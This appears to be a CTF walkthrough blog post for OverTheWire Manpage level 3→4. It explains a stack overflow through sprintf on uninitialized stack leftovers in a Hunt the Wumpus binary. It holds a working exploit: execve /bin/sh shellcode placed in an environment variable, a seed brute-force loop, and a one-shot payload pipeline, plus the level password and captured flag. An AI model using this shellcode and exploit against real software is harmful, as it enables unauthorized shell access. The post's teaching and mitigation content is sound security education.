---
title: "OverTheWire Manpage — Level 3 → 4"
description: "A step by step tutorial for OverTheWire Manpage Level 3 → 4."
pubDate: "2025-06-18"
slug: "overTheWire-Manpage-Level-3-to-4"
category: "Pwn"
series: "manpage"
seriesOrder: 4
difficulty: "Advanced"
tags: ["overthewire", "pwn", "linux", "race-condition", "elf-internals", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/manpage/manpage4.html"
comments: true
readingTime: 5
---

## Login

Use the **manpage3** account from the previous level:

```bash
ssh manpage3@manpage.labs.overthewire.org -p 2224
# password: iaceigicie
```

---

## Goal

Exploit the **Hunt the Wumpus** game to gain a shell. This level ships a patched build that:

* moves the common input buffer into **local** `inp[BUFSIZ]` arrays (size **2048**) in several functions, and
* introduces a new function **`log_winner`** that asks for your first/last name and logs them using `sprintf`.

Moving `inp` onto the stack looks harmless at first glance, and `sscanf` even caps each field at `%100s`. Yet `log_winner` never initializes `lastname`, ignores `sscanf`'s return value, and calls `sprintf` into a **256-byte** buffer. By feeding a long non-whitespace payload into `getnum`'s 2 KB stack buffer right before winning, we leave controlled bytes sitting on the stack for `log_winner` to pick up as `lastname`, **overwrite saved EIP**, and redirect execution to shellcode placed in an environment variable.

---

## Given diff (highlights)

```diff
+#include <stdlib.h>
+#define BUFSIZ 2048
+#define LOGFILE "/dev/null"
+FILE *logfile;
-
-static char inp[BUFSIZ];		/* common input buffer */
+/* each function now has a local: char inp[BUFSIZ]; */
+
+void log_winner()
+{
+    char buf[256];
+    char firstname[256], lastname[256];
+    int t = time(NULL);
+    logfile = fopen(LOGFILE,"a");
+    printf("firstname and lastname?\n");
+    if( !fgets(buf, sizeof buf, stdin) )
+      exit(1);
+
+    sscanf(buf, "%100s %100s", firstname, lastname);
+    sprintf(buf, "%s firstname:%s lastname: %s\n", ctime(&t), firstname, lastname);
+
+    fputs(buf, logfile);
+    fclose(logfile);
+}
@@
-    }
+    }
+    if( finished == WIN )
+        log_winner();
```

---

## Decompiled Functions (full context)

### `main`

```c
int main(int argc,char **argv)
{
    int i;
    uint seed;
    int num;
    int c;

    if ((argc < 2) || (i = strcmp(argv[1],"-s"), i != 0)) {
        seed = time((time_t *)0);
        srand(seed);
    }
    else {
        seed = atoi(argv[2]);
        srand(seed);
    }
    i = getlet("INSTRUCTIONS (Y-N)");
    if (i == 'Y') {
        print_instructions();
    }
badlocs:
    do {
        j = 0;
        while (i = j, j < 6) {
            num = rand();
            save[i] = num % 0x14;
            loc[i]  = save[i];
            j = j + 1;
        }
        j = 0;
        while (j < 6) {
            k = 0;
            while (k < 6) {
                if ((j != k) && (loc[j] == loc[k])) goto badlocs;
                k = k + 1;
            }
            j = j + 1;
        }
        do {
            arrows = 5;
            scratchloc = loc[0];
            puts("HUNT THE WUMPUS");
            do {
                while ( true ) {
                    check_hazards();
                    i = move_or_shoot();
                    if (i != 0) break;
                    move();
                    if (finished != 0) goto LAB_08049267;
                }
                shoot();
            } while (finished == 0);
LAB_08049267:
            if (finished == -1) {
                puts("HA HA HA – YOU LOSE!");
            }
            else {
                if (finished == 1) {
                    log_winner();
                }
            }
            puts("HEE HEE HEE – THE WUMPUS'LL GET YOU NEXT TIME!!");
            j = 0;
            while (j < 6) {
                loc[j] = save[j];
                j = j + 1;
            }
            i = getlet("SAME SETUP (Y-N)");
        } while (i == 'Y');
    } while (true);
}
```

### `getlet`

```c
int getlet(char *prompt)
{
    char *ret;
    int instruct;
    char inp [2048];

    printf("%s\n?",prompt);
    ret = fgets(inp,2048,stdin);
    if (ret != (char *)0x0) {
        instruct = toupper((int)inp[0]);
        return instruct;
    }
    fputc('\n',stdout);
    exit(1);
}
```

### `check_hazards`

```c
void check_hazards(void)
{
    int pos;
    int room;

    puts("");
    k = 0;
    while (k < 3)            /* Check nearby rooms */ {
        pos = cave[loc[0] * 3 + k];
        if (loc[1] == pos) {
            puts("I SMELL A WUMPUS!");
        }
        else {
            if ((loc[2] == pos) || (loc[3] == pos)) {
                puts("I FEEL A DRAFT");
            }
            else {
                if ((loc[4] == pos) || (loc[5] == pos)) {
                    puts("BATS NEARBY!");
                }
            }
        }
        k = k + 1;
    }
    printf("YOU ARE IN ROOM %d\n",loc[0] + 1);
    printf("TUNNELS LEAD TO %d %d %d\n",cave[loc[0] * 3] + 1,
                                       cave[loc[0] * 3 + 1] + 1,
                                       cave[loc[0] * 3 + 2] + 1);
    puts("");
    return;
}
```

### `move_or_shoot`

```c
int move_or_shoot(void)
{
    int ret;
    int c;

    do {
        ret = getlet("SHOOT OR MOVE (S-M)");
        if (ret == 'S') {
            return 1;
        }
    } while (ret != 'M');
    return 0;
}
```

### `shoot` (expanded from your decompile)

```c
void shoot(void)
{
    int i;
    int num;
    int j;
    int j9;
    int k1;

    finished = 0;
    do {
        do {
            num = getnum("NO. OF ROOMS (1–5)");
        } while (num < 1);
    } while (5 < num);
    k = 0;
    while (i = k, k < num) {
        j = getnum("ROOM #");
        path[i] = j + -1;
        if ((1 < k) && (path[k] == path[k - 2]) /* Check not go back */) {
            puts("ARROWS AREN'T THAT CROOKED – TRY ANOTHER ROOM");
            k = k + -1;
        }
        k = k + 1;
    }
    scratchloc = loc[0];
    k = 0;
    do {
        if (num <= k) {
            if (finished == 0) {
                puts("MISSED");
                scratchloc = loc[0];
                move_wumpus();
                arrows = arrows + -1;
                if (arrows < 1) {
                    finished = -1;
                }
            }
            return;
        }
        k1 = 0;
        while (i = scratchloc, k1 < 3) {
            if (cave[scratchloc * 3 + k1] == path[k]) {
                scratchloc = path[k];
                check_shot();
                if (finished != 0) {
                    return;
                }
            }
            k1 = k1 + 1;
        }
        j = rand();
        scratchloc = cave[i * 3 + j % 3];
        check_shot();
        k = k + 1;
    } while ( true );
}
```

### `getnum`

```c
int getnum(char *prompt)
{
    char *buf;
    int ret;
    char inp [2048];

    printf("%s\n?",prompt);
    buf = fgets(inp,2048,stdin);
    if (buf != (char *)0x0) {
        ret = atoi(inp);
        return ret;
    }
    fputc('\n',stdout);
    exit(1);
}
```

### `log_winner`

```c
void log_winner(void)
{
    char *pcVar1;
    time_t t;
    char lastname [256];
    char firstname[256];
    char buf      [256];

    t = time((time_t *)0x0);
    logfile = (FILE *)fopen("/dev/null","a");
    puts("firstname and lastname?");
    pcVar1 = fgets(buf,256,stdin);
    if (pcVar1 == (char *)0x0) {
        /* WARNING: Subroutine does not return */
        exit(1);
    }
    __isoc99_sscanf(buf,"%100s %100s",firstname,lastname);
    pcVar1 = ctime(&t);
    sprintf(buf,"%s firstname:%s lastname: %s\n",pcVar1,firstname,lastname);
    fputs(buf,(FILE *)logfile);
    fclose((FILE *)logfile);
    return;
}
```

---

## Stack Reuse and Memory Mechanics

On 32-bit x86 Linux (`cdecl` ABI), the stack grows downward (`ESP` decreases on allocation, increases on `leave`/`ret`). Crucially, **returning from a C function does not zero its stack frame**—it only restores `ESP` and `EBP`, leaving local array bytes intact in memory until a later call overwrites them.

### 1. How `getnum`'s 2 KB buffer collides with `log_winner`

Trace the call sequence on a winning shot:

1. `main()` calls `shoot()`, which calls `getnum("ROOM #")`, allocating `char inp[2048]` on the stack and calling `fgets(inp, 2048, stdin)`.
2. We send `'1'` followed by `1303 + 209 + 4` bytes with **no spaces**. `atoi(inp)` stops at `'A'`, returning room `1` so the arrow kills the Wumpus (`finished = 1`) while our payload remains on the stack.
3. `getnum` and `shoot` return to `main()`, which immediately calls `log_winner()`.

Inside `log_winner()`, the compiler places three uninitialized `256`-byte buffers on the stack: `buf[256]` closest to saved `EBP`/`EIP`, and `firstname[256]` / `lastname[256]` at lower addresses overlapping the memory previously used by `getnum`'s `inp[2048]`. When `log_winner` reads `"CCCC\n"` and calls `sscanf(buf, "%100s %100s", firstname, lastname)`, `sscanf` fills `firstname`, stops at `'\n'`, and returns `1` without touching `lastname`. Because that return value is ignored, `lastname` still aliases the tail of `getnum`'s leftover buffer:

```text
Low Addresses                                                  High Addresses
◄── Stack grows this way                                     toward main() ──
┌────────────────────────────────────────────────────────────────────────────┐
│ getnum() frame (freed, NOT zeroed):                                        │
│   ['1' + 'A'*1303][        'A'*209 + \x04\xdf\xff\xff        ]['\n\0']     │
└─────────────────────────┬──────────────────────────────────────────────────┘
                          ▼  (overlapped after shoot/getnum return)
┌────────────────────────────────────────────────────────────────────────────┐
│ log_winner() frame:                                                        │
│   [ lastname[256] ] [ firstname[256] ] [ buf[256] ] [saved EBP][saved EIP]  │
│         │                                   ▲            │          │      │
│         └──── sprintf writes upward ────────┴────────────┴──────────┘      │
│               "%s firstname:%s lastname: %s\n" overflows buf -> 0xffffdf04 │
└────────────────────────────────────────────────────────────────────────────┘
```

### 2. Why `sprintf` doesn't clobber its own source string

Notice the ordering in the diagram: `buf[256]` sits at a **higher** address than `lastname`, directly below saved `EBP` and saved `EIP`. When `sprintf(buf, "%s firstname:%s lastname: %s\n", pcVar1, firstname, lastname)` executes:
* `ctime(&t)` (`25` bytes) + `" firstname:"` (`11`) + `"CCCC"` (`4`) + `" lastname: "` (`11`) produces ~`51` bytes of prefix inside `buf`.
* Copying `lastname` (`209` `'A'`s + `4`-byte `0xffffdf04`) produces ~`264` bytes total—overflowing the `256`-byte `buf`, overwriting the `4`-byte saved `EBP`, and landing `0xffffdf04` directly on saved `EIP`.
* Because `sprintf` writes upward toward higher addresses (`buf` → saved `EIP`), it never overwrites `lastname` at lower addresses mid-copy. Once `log_winner` hits `ret`, the CPU pops `0xffffdf04` into `EIP` and jumps to our shellcode.

### 3. Why environment shellcode works here

During `execve(2)`, the kernel places `argv` and `envp` strings near the top of the user-space stack (just below `0xc0000000` on 32-bit x86, or `0xffff...` under 32-bit compatibility on x86_64). Exporting `SC` stores our shellcode at a predictable high address outside the smashed frame, and a `100`-byte `0x90` NOP sled absorbs small shifts from `argv[0]` length or environment differences. Direct ret-to-env shellcode requires no stack canary (`-fno-stack-protector`), an executable stack (`PT_GNU_STACK` with `RWE`, i.e., NX off), and no stack ASLR.

---

## Exploit Strategy

We abuse `sprintf` in `log_winner`: it copies `lastname` unchecked into a **256-byte** buffer, letting us overwrite EIP with an address of shellcode in the environment.

1. **Find a seed** where shooting once to room 1 wins (bruteforce → seed=22).
2. **Put shellcode in env** (NOP sled + execve `/bin/sh`).
3. **Overflow via `getnum`**: send `1` + `'A'*1303` so `lastname` later points into that large region.
4. At `log_winner`, provide `CCCC` for firstname; `lastname` remains the prior **2 KB** content.
5. `sprintf` copies 1300+ bytes into 256-byte `buf`, smashing EIP; overwrite with env shellcode address (example: `0xffffdf04`).

---

## Payload & Exploit

### Brute-force seed

```bash
for s in $(seq 0 999); do
  printf 'N\nS\n1\n1\n' | /manpage/manpage4 -s "$s" 2>/dev/null | grep -q "firstname and lastname\?" \
    && { echo "Success: seed=$s"; break; } || echo "seed $s failed";
done
```

### Env shellcode

```bash
export SC=$(python3 - <<'PY'
sc  = b"\x90"*100
sc += b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e"
sc += b"\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80\x31\xc0\x40\xcd\x80"
print(sc.decode('latin1'))
PY)
# Example address seen: 0xffffdf04 (confirm in your run)
```

### One-shot exploit (seed=22)

```bash
(
python3 - <<'PY'
import sys
# N=no instructions, S=shoot, "1" rooms, then room "1" with huge padding
sys.stdout.write('N\nS\n1\n')
sys.stdout.write('1' + 'A'*1303 + 'A'*209)
sys.stdout.buffer.write(b"\x04\xdf\xff\xff")  # EIP → env shellcode @ 0xffffdf04
sys.stdout.write('\n')
sys.stdout.write('CCCC\n')  # firstname; lastname pointer stays on our big buffer
PY
; cat) | /manpage/manpage4 -s 22
```

You should land in a shell; flag retrieved:

```
vahshaihug
```

---

## Why this works

* **Local 2 KB buffers** (`inp[2048]`) retain our large input; later parsing reuses that memory as `lastname`.
* `sprintf` writes to a **256-byte** stack buffer without bounds checks → classic overflow.
* We control the overwrite to point EIP at our **environment shellcode** → interactive shell.

---

## Troubleshooting

* **Different seed/addresses:** Re-bruteforce seed; verify addresses in `gdb`.
* **Unicode byte issues:** Always emit non-ASCII via `sys.stdout.buffer.write`.
* **No shell:** Ensure `export SC=...` is done in the same shell that runs the target, and keep `; cat` inside the pipeline so `/bin/sh` does not exit immediately on `EOF`.
* **Check ELF protections with `readelf` / `checksec`:** Before building an env-shellcode payload, run `readelf -l /manpage/manpage4 | grep -A1 GNU_STACK` to confirm `RWE` (executable stack/env rather than `RW`), and `checksec --file=/manpage/manpage4` to verify `No canary found` and `No PIE`.
* **Verify offsets and `SC` in `gdb`:** Linux blocks `ptrace` elevation and ignores `LD_PRELOAD` on SUID binaries, and `gdb` injects extra environment variables (`LINES`, `COLUMNS`) that shift stack/env addresses slightly. Run `gdb -q /manpage/manpage4`, set `break *log_winner`, inspect `x/20s *((char **)environ)` to locate `SC=`, and use `info frame` to verify the distance from `buf` to saved `EIP`. Keeping a `100`-byte `0x90` NOP sled lets a mid-sled address like `0xffffdf04` absorb small shifts outside `gdb`.

---

## How Modern Toolchains Stop This Bug Class

This exploit relies on three separate flaws that modern C practices and compiler defaults eliminate independently:

1. **Zero-initialization and return-value checking:** Writing `char firstname[256] = {0}, lastname[256] = {0};` prevents stack leftovers from ever masquerading as strings, and checking `if (sscanf(buf, "%100s %100s", firstname, lastname) != 2)` rejects malformed single-token lines before `sprintf` runs.
2. **Bounded formatting (`snprintf`):** Replacing `sprintf(buf, ...)` with `snprintf(buf, sizeof(buf), ...)` guarantees output never writes past the 256-byte destination buffer.
3. **Compiler & kernel exploit mitigations:** On a modern Linux distribution, **stack canaries** (`-fstack-protector-strong`) place a random guard word right before saved `EBP`/`EIP` and abort on overflow; **NX / DEP** (`PT_GNU_STACK` marked `RW` without `E`) triggers an immediate `SIGSEGV` if `EIP` jumps into `SC` on the stack; and **ASLR** randomizes the stack and environment base address on every `execve`, breaking hardcoded addresses like `0xffffdf04`.

---

**Congrats 🎉** You’ve cleared **Level 3 → 4** — textbook `sprintf` pwn with a fun game twist!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

